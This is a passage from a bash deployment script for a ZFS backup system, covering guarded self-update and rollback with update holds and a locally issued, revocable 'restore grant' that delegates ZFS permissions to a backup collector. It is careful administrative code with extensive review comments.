            if [ -n "$dirty" ]; then
                warn "$REPO_DIR is not clean -- refusing to re-apply $(printf '%.8s' "$current"). Running a mix of reviewed and unreviewed local code as root is exactly what this check exists to prevent. Resolve manually: git -C $REPO_DIR status"
                return 1
            fi
            log "already at $(printf '%.8s' "$current"), but the host was not applied at it (the last deploy.sh failed, or the record predates it) -- applying again"
            apply_repo_to_host "re-apply" "$(printf '%.8s' "$current")" || return 1
            return 0
        fi
        log "already at $(printf '%.8s' "$current") -- nothing to update"
        if [ -e "$CRON_REFRESH_PENDING" ] \
           || [ "$(read_state_file "$CRON_REFRESH_REV" 2>/dev/null)" != "$(printf '%.8s' "$current")" ]; then
            # Like the re-apply above (REV-20261210-B02 F1): cron-refresh --yes installs as root,
            # never from a locally modified tree.
            if [ -n "$dirty" ]; then
                warn "$REPO_DIR is not clean -- the crontabs were not compared with $(printf '%.8s' "$current")"
            else
                refresh_crons "$(printf '%.8s' "$current")"
            fi
        fi
        return 0
    fi

    if [ -n "$dirty" ]; then
        warn "$REPO_DIR is not clean -- refusing to update to $(printf '%.8s' "$target"). Running a mix of reviewed and unreviewed local code as root is exactly what this check exists to prevent. Resolve manually: git -C $REPO_DIR status"
        return 1
    fi

    # Recorded BEFORE the new revision is activated, and restored if activating
    # it fails, so a failed update never eats the rollback point either. F2:
    # if this durable record cannot be written, B is never activated -- a
    # rollback point that might not exist is worse than not updating at all.
    # REPUBLISHED RELEASE HISTORY (owner 2026-11-15, the repository split): the release
    # repository was recreated with a new first commit whose TREE is exactly the release
    # this host runs, so `merge --ff-only` can never succeed again. It is adopted only when
    # the two histories share no commit at all AND the trees are identical -- not one file
    # changes. Any other history that is not a fast-forward still fails below.
    local adopt=0
    if ! git -C "$REPO_DIR" merge-base "$current" "$target" >/dev/null 2>&1 \
       && [ "$(git -C "$REPO_DIR" rev-parse "$current^{tree}")" = "$(git -C "$REPO_DIR" rev-parse "$target^{tree}")" ]; then
        adopt=1
    fi

    local prior=""
    if [ -e "$PREV_REV_FILE" ]; then
        prior=$(read_state_file "$PREV_REV_FILE") || { warn "could not read $PREV_REV_FILE -- refusing to update with an unreadable rollback point"; return 1; }
    fi
    write_state_file "$PREV_REV_FILE" "$current"         || { warn "could not durably record $current at $PREV_REV_FILE -- refusing to activate $(printf '%.8s' "$target") without a working rollback point"; return 1; }

    local _move_ok=1
    if [ "$adopt" -eq 1 ]; then
        git -C "$REPO_DIR" reset -q --hard "$target" >/dev/null 2>&1 || _move_ok=0
    else
        git -C "$REPO_DIR" merge --ff-only "$target" >/dev/null 2>&1 || _move_ok=0
    fi
    if [ "$_move_ok" -eq 0 ]; then
        # Best-effort restoration of the pointer this function itself just
        # overwrote. If THAT also fails, the state is genuinely uncertain --
        # the safe response is an automatic hold, not silent hourly retries.
        local _restore_ok=1
        if [ -n "$prior" ]; then
            write_state_file "$PREV_REV_FILE" "$prior" || _restore_ok=0
        else
            remove_state_file "$PREV_REV_FILE" || _restore_ok=0
        fi
        if [ "$_restore_ok" -eq 0 ]; then
            warn "fast-forward to $(printf '%.8s' "$target") failed AND the rollback pointer at $PREV_REV_FILE could not be restored -- state is uncertain, holding automatic updates"
            emergency_disable "held automatically: rollback-pointer restore failed after a bad fast-forward on $(date '+%Y-%m-%d %H:%M:%S')" \
                || warn "emergency circuit breaker also failed -- $UPDATE_STATE_DIR needs manual attention before the next hourly run"
        fi
        warn "fast-forward to $(printf '%.8s' "$target") failed -- still on $(printf '%.8s' "$current"). Local modifications in $REPO_DIR are the usual cause: git -C $REPO_DIR status"
        return 1
    fi
    if [ "$adopt" -eq 1 ]; then
        log "adopted the republished release history: $(printf '%.8s' "$current") -> $(printf '%.8s' "$target"), the same files (no common commit, identical tree; rollback point recorded)"
    else
        log "updated $(printf '%.8s' "$current") -> $(printf '%.8s' "$target") (rollback point recorded)"
    fi
    # A checkout that advanced while the installed scripts did not is not an
    # updated host, and returning 0 for it is fail-open.
    apply_repo_to_host "update" "$(printf '%.8s' "$target")" || return 1
    return 0
}

do_rollback() {
    [ -d "$REPO_DIR/.git" ] || die "no git checkout at $REPO_DIR"
    ensure_update_state_dir || die "$UPDATE_STATE_DIR is not safe to use as update-control state -- see above"
    local target
    target=$(read_state_file "$PREV_REV_FILE") || die "no previous revision recorded at $PREV_REV_FILE (or it is not a plain file) -- nothing to roll back to. Pick a revision manually: git -C $REPO_DIR log --oneline"
    [ -n "$target" ] || die "$PREV_REV_FILE is empty -- nothing to roll back to"
    local from
    from=$(git -C "$REPO_DIR" rev-parse HEAD) || die "cannot resolve current HEAD in $REPO_DIR"
    git -C "$REPO_DIR" cat-file -e "${target}^{commit}" 2>/dev/null         || die "recorded revision $target is not in $REPO_DIR -- resolve manually"

    # F2: the hold is written BEFORE the reset, not after. If the reset then
    # fails partway, the host must come up HELD -- not silently retry the same
    # revision on the next hourly run because nothing ever recorded the
    # attempt. This also satisfies "never report success without a hold": if
    # this write fails, rollback aborts before touching the checkout at all.
    write_state_file "$UPDATE_HOLD_FILE"         "rollback $(printf '%.8s' "$from") -> $(printf '%.8s' "$target") started $(date '+%Y-%m-%d %H:%M:%S')"         || die "could not record an update hold at $UPDATE_HOLD_FILE -- refusing to roll back without one. Fix $UPDATE_STATE_DIR and retry."
    sync_hold_marker

    if ! git -C "$REPO_DIR" reset --hard "$target" >/dev/null 2>&1; then
        emergency_disable "rollback to $(printf '%.8s' "$target") FAILED at $(date '+%Y-%m-%d %H:%M:%S') -- checkout may be inconsistent, held for manual investigation" \
            || warn "emergency circuit breaker also failed after a failed reset -- $UPDATE_STATE_DIR needs manual attention immediately"
        die "git reset --hard $target failed -- automatic updates remain HELD, investigate $REPO_DIR manually"
    fi

    write_state_file "$UPDATE_HOLD_FILE"         "rolled back from $(printf '%.8s' "$from") to $(printf '%.8s' "$target") on $(date '+%Y-%m-%d %H:%M:%S')"         || warn "rollback succeeded but could not refresh the hold message at $UPDATE_HOLD_FILE (the hold from before the reset is still in place)"

    # Re-generate at the OLD revision -- a rollback that leaves the newer
    # generated scripts installed is the same defect mirrored, and worse,
    # because the operator has just been told the host is back on old code.
    #
    # REV-20261028-181: a failed re-application is NOT a rollback. It used to be
    # a warning followed by "rolled back" and rc 0, so an operator or a script
    # read success while the installed scripts were still (part of) the newer
    # revision. Now: the hold stays and says so, nothing retries, rc 1.
    if ! apply_repo_to_host "rollback" "$(printf '%.8s' "$target")"; then
        write_state_file "$UPDATE_HOLD_FILE" \
            "rollback $(printf '%.8s' "$from") -> $(printf '%.8s' "$target") INCOMPLETE on $(date '+%Y-%m-%d %H:%M:%S'): checkout at $(printf '%.8s' "$target"), re-deployment FAILED -- host is a mixture" \
            || warn "could not refresh the hold message at $UPDATE_HOLD_FILE (the hold from before the reset is still in place)"
        warn "rollback INCOMPLETE: the CHECKOUT is back at $(printf '%.8s' "$target"), but re-deploying the host at that revision FAILED -- the installed scripts may still be (partly) from $(printf '%.8s' "$from"). This host is a mixture: do not rely on it."
        local _gd=""; [ -e "$GRANT_DATASETS_FILE" ] && _gd=$(read_state_file "$GRANT_DATASETS_FILE")
        warn "automatic updates stay HELD and nothing retries. Read $UPDATE_STATE_DIR/last-apply.log, fix the cause, then re-deploy this revision by hand: bash ${REPO_DIR}/deploy.sh${_gd:+ --grant-datasets=$_gd}"
        return 1
    fi
    log "rolled back $(printf '%.8s' "$from") -> $(printf '%.8s' "$target")"
    log "AUTOMATIC UPDATES ARE NOW HELD -- without this the next hourly run would pull the same revision straight back."
    log "When the fix is on main:  bash $REPO_DIR/deploy.sh --resume-updates"
    return 0
}

do_resume_updates() {
    ensure_update_state_dir || die "$UPDATE_STATE_DIR is not safe to use as update-control state -- see above"
    if [ -L "$UPDATE_HOLD_FILE" ]; then
        die "$UPDATE_HOLD_FILE is a symlink -- refusing to touch it. Resolve manually: ls -la $UPDATE_HOLD_FILE"
    fi

    local had_hold=0 hold_content=""
    if [ -e "$UPDATE_HOLD_FILE" ]; then
        had_hold=1
        hold_content=$(read_state_file "$UPDATE_HOLD_FILE")
        log "removing update hold ($hold_content)"
        remove_state_file "$UPDATE_HOLD_FILE" || die "could not remove $UPDATE_HOLD_FILE -- hold left in place, refusing to update"
        [ -e "$UPDATE_HOLD_FILE" ] && die "removal of $UPDATE_HOLD_FILE did not take effect -- hold left in place, refusing to update"
    else
        log "no update hold in place -- nothing to resume"
    fi

    do_self_update
    local rc=$?
    # F2: an explicit --resume-updates that turns around and fails must not
    # leave the host silently eligible for hourly retries -- restore the hold
    # rather than defaulting open.
    if [ "$rc" -ne 0 ] && [ "$had_hold" -eq 1 ]; then
        warn "the explicit update after --resume-updates failed -- restoring the hold rather than leaving automatic updates enabled"
        emergency_disable "restored after a failed --resume-updates on $(date '+%Y-%m-%d %H:%M:%S') -- previous hold was: $hold_content" \
            || warn "emergency circuit breaker also failed after a failed resume -- automatic updates may retry hourly. Investigate $UPDATE_STATE_DIR manually."
    fi
    return "$rc"
}

# The update path, not a deployment. Dispatched BEFORE the root check and before
# every phase (apt, cron, alerting): cron runs the first one hourly, and a
# rollback has to work when the thing being rolled back is what broke.
#
# No id check here on purpose. What actually protects these is the filesystem --
# $REPO_DIR is root-owned, so a non-root caller cannot reset it, and gets a plain
# git error saying so. An id check instead would have made the whole path
# untestable without root, and a test that needs root is a test whose own
# mistakes edit a live host. (The caveat this comment used to name -- the state
# dir being group zfsalert and group-writable -- is REV-20260729-004 F1, fixed
# above: $UPDATE_STATE_DIR is root-private now, separate from the alert dir.)
#
# REV-20260730-001 F1: once Phase 5 (auto-pull) has deployed update-control.sh outside
# $REPO_DIR, prefer it unconditionally -- it is immune to whatever $REPO_DIR
# was just rolled back to, which the functions above (still built INTO
# $REPO_DIR/deploy.sh) are not. `exec` replaces this process entirely on
# success; the functions above only ever run as the bootstrap fallback for a
# host that has never deployed the wrapper yet.
DEPLOYED_UPDATE_CONTROL="$UPDATE_STATE_DIR/update-control.sh"
exec_deployed_update_control() {
    [ -e "$DEPLOYED_UPDATE_CONTROL" ] || return 1
    if [ -L "$DEPLOYED_UPDATE_CONTROL" ]; then
        warn "$DEPLOYED_UPDATE_CONTROL is a symlink -- refusing to exec through it, falling back to the logic built into this checkout"
        return 1
    fi
    [ -x "$DEPLOYED_UPDATE_CONTROL" ] || return 1
    exec "$DEPLOYED_UPDATE_CONTROL" "$1"
}
if [ "$SELF_UPDATE" -eq 1 ]; then exec_deployed_update_control --self-update; do_self_update; exit $?; fi
if [ "$ROLLBACK" -eq 1 ]; then exec_deployed_update_control --rollback; do_rollback; exit $?; fi
if [ "$RESUME_UPDATES" -eq 1 ]; then exec_deployed_update_control --resume-updates; do_resume_updates; exit $?; fi
if [ "$HOLD_UPDATES" -eq 1 ]; then exec_deployed_update_control --hold-updates; do_hold_updates; exit $?; fi
# REV-20261214-B16: host options for rotate_beep; they never reach the deployment phases.
if [ "$ENABLE_BEEP" -eq 1 ] && [ "$DISABLE_BEEP" -eq 1 ]; then die "--enable-beep and --disable-beep exclude each other"; fi
if [ "$ENABLE_BEEP" -eq 1 ]; then do_enable_beep; exit $?; fi
if [ "$DISABLE_BEEP" -eq 1 ]; then do_disable_beep; exit $?; fi
if [ "$BEEP_STATUS" -eq 1 ]; then do_beep_status; exit $?; fi

# ==============================================================================
# RESTORE GRANT -- the fact on THIS machine that lets a collector overwrite it
# ==============================================================================
#
# Owner decision, 2026-08-26/27: the COLLECTOR starts a restore. It connects to
# the broken machine and writes. That is the direction the owner chose, and it
# is the reason this file exists at all: under the pull form the machine being
# overwritten would have been the one asking, and no capability to write onto
# another machine would ever have to exist.
#
# Under push it does. So the grant is the whole of the safety, and its two
# properties are the ones that make it worth anything:
#
#   * it is created HERE, by root, locally, on the machine at risk -- never by
#     the collector and never over the link;
#   * `replace` is never implied. A grant lets the collector write into free
#     space; destroying what is already there has to be said out loud, in the
#     grant, at a moment when nothing is broken and nobody is in a hurry.
#
# The grant does not expire and is not single-use (owner: a recovery may take an
# hour or a weekend, and a grant that dies mid-recovery dies at the worst
# possible moment). The price of that is a grant left behind stays live, so
# --show-restore exists and the gate reports it.
restore_grant_label_ok() {   # <label>
    case "${1:-}" in
        ''|.|..)              return 1 ;;
        *[!A-Za-z0-9._-]*)    return 1 ;;
    esac
    return 0
}

restore_grant_path() {   # <label>
    printf '%s/%s' "$RESTORE_GRANT_DIR" "$1"
}

# A REVOCATION IN PROGRESS (REV-20261016-147). `--deny-restore` used to unlink the
# grant BEFORE revoking the ZFS delegation, so a failed revocation left no record:
# the next `--deny-restore` saw "no grant", resumed this host's writers and said 0
# while the collector's account could still receive/rollback/create in the scope.
# Now the grant is MOVED here first -- the declaration is gone at once (the gate
# reads only RESTORE_GRANT_DIR/<label>), the facts are kept -- and the record is
# removed only after the revocation is proven. A sibling directory, not a name in
# RESTORE_GRANT_DIR: a label may contain dots, so no suffix can be told from a label.
RESTORE_REVOKE_DIR="${RESTORE_REVOKE_DIR:-${RESTORE_GRANT_DIR}.revoking}"
restore_revoke_path() {   # <label>
    printf '%s/%s' "$RESTORE_REVOKE_DIR" "$1"
}
# Pause markers this grant took (zfs-backup.sh pause-writers tags PAUSED_BY_GRANT).
restore_grant_owned_pauses() {   # <label> -> one marker path per line
    local _op_m
    for _op_m in "${RELATIONSHIPS_DIR:-$PAIR_GATE_STATE_DIR}"/*/paused; do
        [ -f "$_op_m" ] || continue
        grep -qxF "PAUSED_BY_GRANT=\"$1\"" "$_op_m" 2>/dev/null && printf '%s\n' "$_op_m"
    done
}

# The modes a grant permits, as a stable, comparable string.
restore_grant_modes() {   # <replace 0|1>
    if [ "${1:-0}" -eq 1 ]; then printf 'create rewind replace'; else printf 'create rewind'; fi
}

restore_grant_read_modes() {   # <path> -> the modes it records, or nothing
    [ -r "$1" ] || return 1
    sed -n 's/^RESTORE_GRANT_MODES="\(.*\)"$/\1/p' "$1" 2>/dev/null | head -1
}

restore_grant_delegate() {   # <account> <datasets, space-separated>
    local account="$1" _rg_ds _rg_failed=0 _rg_gone=""
    [ -n "${2:-}" ] || return 0
    for _rg_ds in $2; do
        # A dataset that is not there cannot carry a delegation, and "could not
        # delegate" would read as a permission problem. Named as what it is: a
        # child of a destroyed scope that the restore itself will recreate under
        # its parent's delegation.
        if ! zfs list -H -o name -- "$_rg_ds" >/dev/null 2>&1; then
            _rg_gone="$_rg_gone $_rg_ds"; continue
        fi
        zfs allow -u "$account" "$RESTORE_ZFS_PERMS" -- "$_rg_ds" 2>/dev/null \
            || { warn "could not delegate ($RESTORE_ZFS_PERMS) to '$account' on '$_rg_ds'"; _rg_failed=1; }
    done
    if [ "$_rg_failed" -eq 0 ]; then
        log "  delegated:    $RESTORE_ZFS_PERMS to '$account' on the datasets present"
    else
        warn "  the grant FILE is written but the delegation is incomplete -- a restore will be refused by ZFS, not by the grant. Fix the allow above and re-run."
    fi
    [ -z "$_rg_gone" ] || log "  not here (nothing to delegate on):$_rg_gone -- a dataset under a delegated parent comes back under the parent's delegation when the restore recreates it"
}

# THE RESTORE NAMESPACE: <pool>/restore on every pool of the scope.
#
# A restore "beside" the original (restore A A --onto <pool>/restore/<name>)
# lands OUTSIDE the delegated scope, and the account may create nothing there:
# measured 2026-10-15, pve9 -> pve9b, "cannot create 'hdd/restore/docs-test':
# permission denied". Owner decision the same day (option a): the grant also
# covers <pool>/restore -- a dataset that holds recoveries only -- and the
# revocation takes it back with the rest. Created when missing; never destroyed
# here, because what it holds is recovered data.
#
# `mount` on top of the scope's modes: on a dataset the account has no other
# delegation for, `zfs create` and `zfs receive` of a new child need it.
RESTORE_NS_PERMS="${RESTORE_NS_PERMS:-$RESTORE_ZFS_PERMS,mount}"
# WHAT WAS MOUNTED WHEN THE GRANT WAS ISSUED (P10, owner 2026-10-15). A restore IN PLACE
# leaves the target's datasets unmounted (the stream carries canmount=noauto; the
# rewind/replace unmounts), and the delegated account cannot mount them back -- measured
# on pve9b: "Insufficient privileges". Root on this machine can, and root comes back
# here anyway to take the grant back. So the grant records the mounted ones and
# --deny-restore mounts again those the restore left unmounted. Nothing else is mounted:
# what was not mounted before stays as the recovery left it.
restore_grant_mounted_now() {   # <datasets, space-separated> -> the mounted filesystems among them
    local _m_ds _m
    for _m_ds in $1; do
        _m="$(zfs get -H -o value mounted -- "$_m_ds" 2>/dev/null)"
        [ "$_m" = yes ] && printf '%s\n' "$_m_ds"
    done | tr '\n' ' ' | sed 's/ $//'
}
restore_grant_remount() {   # <datasets recorded as mounted>
    local _r_ds _r
    # Parents before children: a child mounts under its parent's mountpoint.
    for _r_ds in $(printf '%s\n' $1 | awk -F/ '{ print NF "\t" $0 }' | sort -n | cut -f2); do
        zfs list -H -o name -- "$_r_ds" >/dev/null 2>&1 \
            || { warn "  was mounted at grant time, now gone: $_r_ds -- nothing to mount"; continue; }
        _r="$(zfs get -H -o value mounted -- "$_r_ds" 2>/dev/null)"
        [ "$_r" = no ] || continue
        if zfs mount -- "$_r_ds" 2>/dev/null; then
            log "  mounted again: $_r_ds (it was mounted when the grant was issued)"
        else
            warn "  could not mount $_r_ds again -- check: zfs get canmount,mountpoint $_r_ds"
        fi
    done
}

restore_grant_namespaces() {   # <datasets, space-separated> -> "<pool>/restore" per pool, one per line
    local _ns_ds
    for _ns_ds in $1; do printf '%s/restore\n' "${_ns_ds%%/*}"; done | sort -u
}
restore_grant_namespace_delegate() {   # <account> <datasets>
    local account="$1" _ns _ns_failed=0
    for _ns in $(restore_grant_namespaces "$2"); do
        if ! zfs list -H -o name -- "$_ns" >/dev/null 2>&1; then
            zfs create -- "$_ns" 2>/dev/null \
                || { warn "could not create the restore namespace '$_ns'"; _ns_failed=1; continue; }
            log "  created:      $_ns (the restore namespace -- recoveries beside the original land here)"
        fi
        zfs allow -u "$account" "$RESTORE_NS_PERMS" -- "$_ns" 2>/dev/null \
            || { warn "could not delegate ($RESTORE_NS_PERMS) to '$account' on '$_ns'"; _ns_failed=1; continue; }
        log "  delegated:    $RESTORE_NS_PERMS to '$account' on $_ns (restores beside the original)"
    done
    [ "$_ns_failed" -eq 0 ] || warn "  a restore BESIDE the original will be refused by ZFS on the namespace named above; in place is not affected"
}

# restore_grant_pause_writers <label> <datasets> / restore_grant_resume_writers <label>
#
# This host's OWN relationships that write into the restore scope are paused
# while the grant stands (zfs-backup.sh pause-writers / resume-writers; see
# there). The collector pauses only its side; without this, a pull or prune
# here kept writing into the dataset being overwritten (pve9, 2026-10-15).
restore_grant_pause_writers() {
    local label="$1" datasets="$2"
    # shellcheck disable=SC2086  # a space-separated dataset list, one word each
    bash "$_DEPLOY_DIR/zfs-backup.sh" pause-writers "$label" $datasets \
        || die "--allow-restore=$label: could not pause this host's relationships that write into the scope -- the grant was NOT written. Nothing may write to a dataset that is being restored onto."
}
restore_grant_resume_writers() {
    bash "$_DEPLOY_DIR/zfs-backup.sh" resume-writers "$1" \
        || warn "--deny-restore=$1: resuming the relationships this grant paused failed -- check: ls ${RELATIONSHIPS_DIR:-/var/lib/zfs-snapshot-all/relationships}/*/paused"
}

do_allow_restore() {
    local label="$ALLOW_RESTORE_LABEL"
    [ "$(id -u)" -eq 0 ] || die "--allow-restore must run as root ON THIS MACHINE. The point of the grant is that the machine at risk issues it locally; a grant that could be created any other way would not be one."
    restore_grant_label_ok "$label" \
        || die "--allow-restore='$label' is not a valid relationship label (letters, digits, dot, dash, underscore)"

    # The relationship has to EXIST here. A grant naming a relationship this
    # host has never enrolled is a typo, and a typo that silently creates a
    # live permission is the failure this whole mechanism is about.
    [ -d "$PAIR_GATE_STATE_DIR/$label" ] \
        || die "no relationship '$label' is enrolled on this host ($PAIR_GATE_STATE_DIR/$label does not exist) -- a grant for a relationship that does not exist would be a permission nobody can see. Check the label with: ls $PAIR_GATE_STATE_DIR"
    restore_grant_lock "--allow-restore=$label"

    # WHO and WHAT, from the file that already recorded them: the peer manifest
    # this host wrote when it was joined. Same source as the backup delegation,
    # so a restore can never be granted on a wider scope than the relationship
    # was ever given, and nothing has to be typed twice at three in the morning.
    #
    # Read through peer_manifest_path and record_load, the way every other
    # reader in this file does it. A hand-rolled parser here would be a second
    # opinion about the manifest's format.
    local _pm; _pm="$(peer_manifest_path "$label")"
    [ -r "$_pm" ] || die "--allow-restore=$label: no pairing manifest at $_pm -- this host has no record of that relationship, so there is nobody to delegate to and no scope to delegate over."
    record_load manifest "$_pm"
    local account="${PEER_JOIN_ACCOUNT:-}"
    local RESTORE_GRANT_DATASETS="${PEER_JOIN_GRANTED_DATASETS:-}"
    [ -n "$account" ] || die "--allow-restore=$label: the manifest names no account, so a grant file would say yes to nobody."
    [ -n "$RESTORE_GRANT_DATASETS" ] || die "--allow-restore=$label: the manifest records no granted datasets, so the restore would have no scope. Refusing rather than guessing one."

    local want; want="$(restore_grant_modes "$ALLOW_RESTORE_REPLACE")"
    local gpath; gpath="$(restore_grant_path "$label")"

    # A revocation that did not finish is not a clean slate to grant onto: its record
    # holds what the retry still has to undo (REV-20261016-147).
    [ ! -e "$(restore_revoke_path "$label")" ] \
        || die "--allow-restore=$label: a previous --deny-restore=$label has not finished revoking the delegation ($(restore_revoke_path "$label")). Finish it first: $0 --deny-restore=$label"

    if [ -f "$gpath" ]; then
        local have; have="$(restore_grant_read_modes "$gpath")" || have=""
        if [ "$have" = "$want" ]; then
            # Converges on a retry, the same way the gate's own `disable` verb
            # does: re-asserting what is already true is a success, and the
            # ORIGINAL grant time is the useful fact, so it is kept.
            #
            # THE DELEGATION IS RE-ASSERTED, not assumed (2026-10-15, pve9b). A
            # `zfs allow` lives on the dataset, so a scope root destroyed and
            # recreated by root -- the repair the collector's refusal names --
            # comes back with no delegation while this file still says yes. The
            # re-issue used to answer "nothing changed" and leave it that way.
            log "restore grant for '$label' already says exactly this ($want) -- the file is unchanged; re-applying the delegation"
            restore_grant_pause_writers "$label" "$RESTORE_GRANT_DATASETS"
            restore_grant_delegate "$account" "$RESTORE_GRANT_DATASETS"
            restore_grant_namespace_delegate "$account" "$RESTORE_GRANT_DATASETS"
            return 0
        fi
        die "a restore grant for '$label' already exists and says '${have:-<unreadable>}', not '$want'. Changing what a live grant permits is not a side effect of re-issuing it -- take it back first, deliberately:
    $0 --deny-restore=$label
  then grant again with the modes you want."
    fi

    # PAUSE FIRST, then permit: a grant that exists while this host's own jobs
    # still write into the scope is the half-state the pause is for.
    restore_grant_pause_writers "$label" "$RESTORE_GRANT_DATASETS"

    mkdir -p "$RESTORE_GRANT_DIR" || die "could not create $RESTORE_GRANT_DIR"
    # root:root, and NOT group-writable. See the comment on RESTORE_GRANT_DIR:
    # the relationship's own state directory is group-writable by the delegated
    # account by design, so a grant kept there could be written by the very
    # account it exists to restrain.
    chown root:root "$RESTORE_GRANT_DIR" 2>/dev/null || :
    chmod 0755 "$RESTORE_GRANT_DIR" 2>/dev/null || :

    local tmp; tmp="$(mktemp "$RESTORE_GRANT_DIR/.grant.XXXXXX")" || die "could not write in $RESTORE_GRANT_DIR"
    {
        printf '# Restore grant. Written by deploy.sh --allow-restore on this host.\n'
        printf '# It permits the collector of relationship %s to restore ONTO this\n' "$label"
        printf '# machine. It does not expire; take it back with:\n'
        printf '#     deploy.sh --deny-restore=%s\n' "$label"
        printf 'RESTORE_GRANT_LABEL="%s"\n' "$label"
        printf 'RESTORE_GRANT_MODES="%s"\n' "$want"
        printf 'RESTORE_GRANT_AT="%s"\n' "$(date -Is 2>/dev/null || date)"
        printf 'RESTORE_GRANT_BY="%s@%s"\n' "${SUDO_USER:-root}" "$(hostname -s 2>/dev/null || hostname)"
        # WHAT the grant covers, not only what it permits. Until 2026-08-28 this
        # file recorded the modes and left the scope implicit -- readable only by
        # going back to the pairing manifest it was built from.
        #
        # The collector needs it, for one reason that is not bookkeeping:
        # `replace` destroys a dataset and recreates it, and a `zfs allow` lives
        # ON the dataset. Replacing the ROOT of the delegated scope therefore
        # destroys the delegation, and recreating it needs permission on the
        # PARENT -- which a delegated account does not have and should not.
        # Measured on the lab that day: it left the target with no dataset, no
        # grant, and no way for the account to make either.
        #
        # So the roots travel with the grant, and the restore refuses that one
        # shape before the engine runs.
        printf 'RESTORE_GRANT_DATASETS="%s"\n' "$RESTORE_GRANT_DATASETS"
        # WHO it was delegated to (REV-20261023-170): another grant's withdrawal reads
        # this to tell whether the shared <pool>/restore delegation is still needed.
        printf 'RESTORE_GRANT_ACCOUNT="%s"\n' "$account"
        # Where a restore BESIDE the original may land (restore_grant_namespaces).
        printf 'RESTORE_GRANT_NAMESPACES="%s"\n' "$(restore_grant_namespaces "$RESTORE_GRANT_DATASETS" | tr '\n' ' ' | sed 's/ $//')"
        # What --deny-restore mounts again (restore_grant_mounted_now).
        printf 'RESTORE_GRANT_MOUNTED="%s"\n' "$(restore_grant_mounted_now "$RESTORE_GRANT_DATASETS")"
    } > "$tmp" || { rm -f "$tmp"; die "could not write the grant"; }
    chown root:root "$tmp" 2>/dev/null || :
    chmod 0644 "$tmp" 2>/dev/null || :
    mv -f "$tmp" "$gpath" || { rm -f "$tmp"; die "could not install $gpath"; }

    # THE DELEGATION, and it is not a convenience: without it the grant is a file
    # saying yes next to an account that cannot act. Done AFTER the file, so a
    # failure here leaves a grant that refuses rather than a capability nobody
    # declared -- the safe order of the two.
    restore_grant_delegate "$account" "$RESTORE_GRANT_DATASETS"
    restore_grant_namespace_delegate "$account" "$RESTORE_GRANT_DATASETS"

    log "restore grant WRITTEN: $gpath"
    log "  relationship: $label"
    log "  permits:      $want"
    if [ "$ALLOW_RESTORE_REPLACE" -eq 1 ]; then
        warn "  REPLACE IS INCLUDED. The collector for '$label' may now DESTROY data on this machine and put an older copy in its place. That is what you asked for; it stays true until you run: $0 --deny-restore=$label"
    else
        log "  replace:      NO -- the collector may write where there is free space, and may not overwrite what is already here. Add --replace only if you mean it."
    fi
    log "  this grant does NOT expire. See it with: $0 --show-restore=$label"
    return 0
}

# A RAW RECOVERY COMES BACK LOCKED (owner, 2026-10-23): what came back raw onto this
# machine gets its key again when the grant is taken back -- root here holds the key, the
# collector never did. The rule and its safety are lib-rekey.sh's (shared with a local
# recovery in zfs-restore.sh); this only says which keys and which datasets.
restore_grant_rekey() {   # <scope datasets> -> log lines; never fails the withdrawal
    local scope="$1" _rk_s _rk_root _rk_kl _rk_keys="" _rk_line
    # Keys: the key files of the encryption roots in the grant's scope -- what the
    # recovery came from. The rest is lib-rekey.sh, shared with a local recovery.
    for _rk_s in $scope; do
        _rk_root="$(zfs get -H -o value encryptionroot -- "$_rk_s" 2>/dev/null)"
        case "$_rk_root" in ''|-) continue ;; esac
        _rk_kl="$(zfs get -H -o value keylocation -- "$_rk_root" 2>/dev/null)"
        case "$_rk_kl" in file://*) case " $_rk_keys " in *" $_rk_kl "*) ;; *) _rk_keys="$_rk_keys $_rk_kl" ;; esac ;; esac
    done
    # shellcheck disable=SC2046  # the namespaces, one word each
    rekey_raw_recovered "$_rk_keys" $scope $(restore_grant_namespaces "$scope") | while IFS= read -r _rk_line; do
        case "$_rk_line" in
            "OK "*)   log  "  key:          ${_rk_line#OK }" ;;
            "WARN "*) warn "  key:          ${_rk_line#WARN }" ;;
        esac
    done
    return 0
}

# ONE GRANT TRANSACTION AT A TIME (REV-20261023-170 R1). Two withdrawals of grants that
# share <pool>/restore each moved their own record to grants.revoking, each saw the other
# as a pending owner, both skipped the unallow and both reported success -- leaving the
# capability delegated with no record at all. Every --allow-restore / --deny-restore takes
# this lock BEFORE it reads or moves a record and holds it to exit (fd 9; the kernel drops
# it when the process dies, so a crashed holder blocks nobody -- its pending record stays
# for the retry). One lock for all labels: the namespace is shared across labels.
restore_grant_lock() {   # <what, for the message>
    local lf="${RESTORE_GRANT_DIR}.lock"
    mkdir -p "${lf%/*}" 2>/dev/null || :
    command -v flock >/dev/null 2>&1 \
        || die "$1: flock(1) is missing, so this cannot be serialized with another grant or withdrawal -- nothing was changed. Install util-linux."
    exec 9>>"$lf" || die "$1: could not open the lock $lf -- nothing was changed"
    flock -w "${RESTORE_GRANT_LOCK_WAIT:-300}" 9 \
        || die "$1: another --allow-restore/--deny-restore on this host still holds $lf -- nothing was changed; run it again when that one has finished"
}

# THE RESTORE NAMESPACE IS SHARED (REV-20261023-170). Every scope on a pool maps to the
# same <pool>/restore, and ZFS keeps ONE permission set per (dataset, account) -- two
# relationships to one peer (one zfsbackup-<peer> account, disjoint scopes on one pool)
# hold the same tuple. Withdrawing one grant must not unallow what the other still
# needs: this names every OTHER grant, standing or still being revoked, whose account
# and scope need <namespace>. Its account comes from its record, else from its pairing
# manifest; a grant whose account cannot be told keeps nothing alive -- another
# account's tuple is neither retained nor revoked by guesswork.
restore_ns_other_owners() {   # <label being withdrawn> <account> <namespace> -> labels, one per line
    local self="$1" acct="$2" ns="$3" _f _l _a _ds _pm _mf
    for _f in "$RESTORE_GRANT_DIR"/* "$RESTORE_REVOKE_DIR"/*; do
        [ -f "$_f" ] || continue
        _l="${_f##*/}"
        case "$_l" in .*) continue ;; esac
        [ "$_l" = "$self" ] && continue
        restore_grant_label_ok "$_l" || continue
        _ds="$(sed -n 's/^RESTORE_GRANT_DATASETS="\(.*\)"$/\1/p' "$_f" 2>/dev/null | head -1)"
        # The account recorded at grant time first, by name -- not whichever line comes first.
        _a="$(sed -n 's/^RESTORE_GRANT_ACCOUNT="\(.*\)"$/\1/p' "$_f" 2>/dev/null | head -1)"
        [ -n "$_a" ] || _a="$(sed -n 's/^RESTORE_REVOKE_ACCOUNT="\(.*\)"$/\1/p' "$_f" 2>/dev/null | head -1)"
        _pm="$(peer_manifest_path "$_l")"
        if { [ -z "$_a" ] || [ -z "$_ds" ]; } && [ -r "$_pm" ]; then
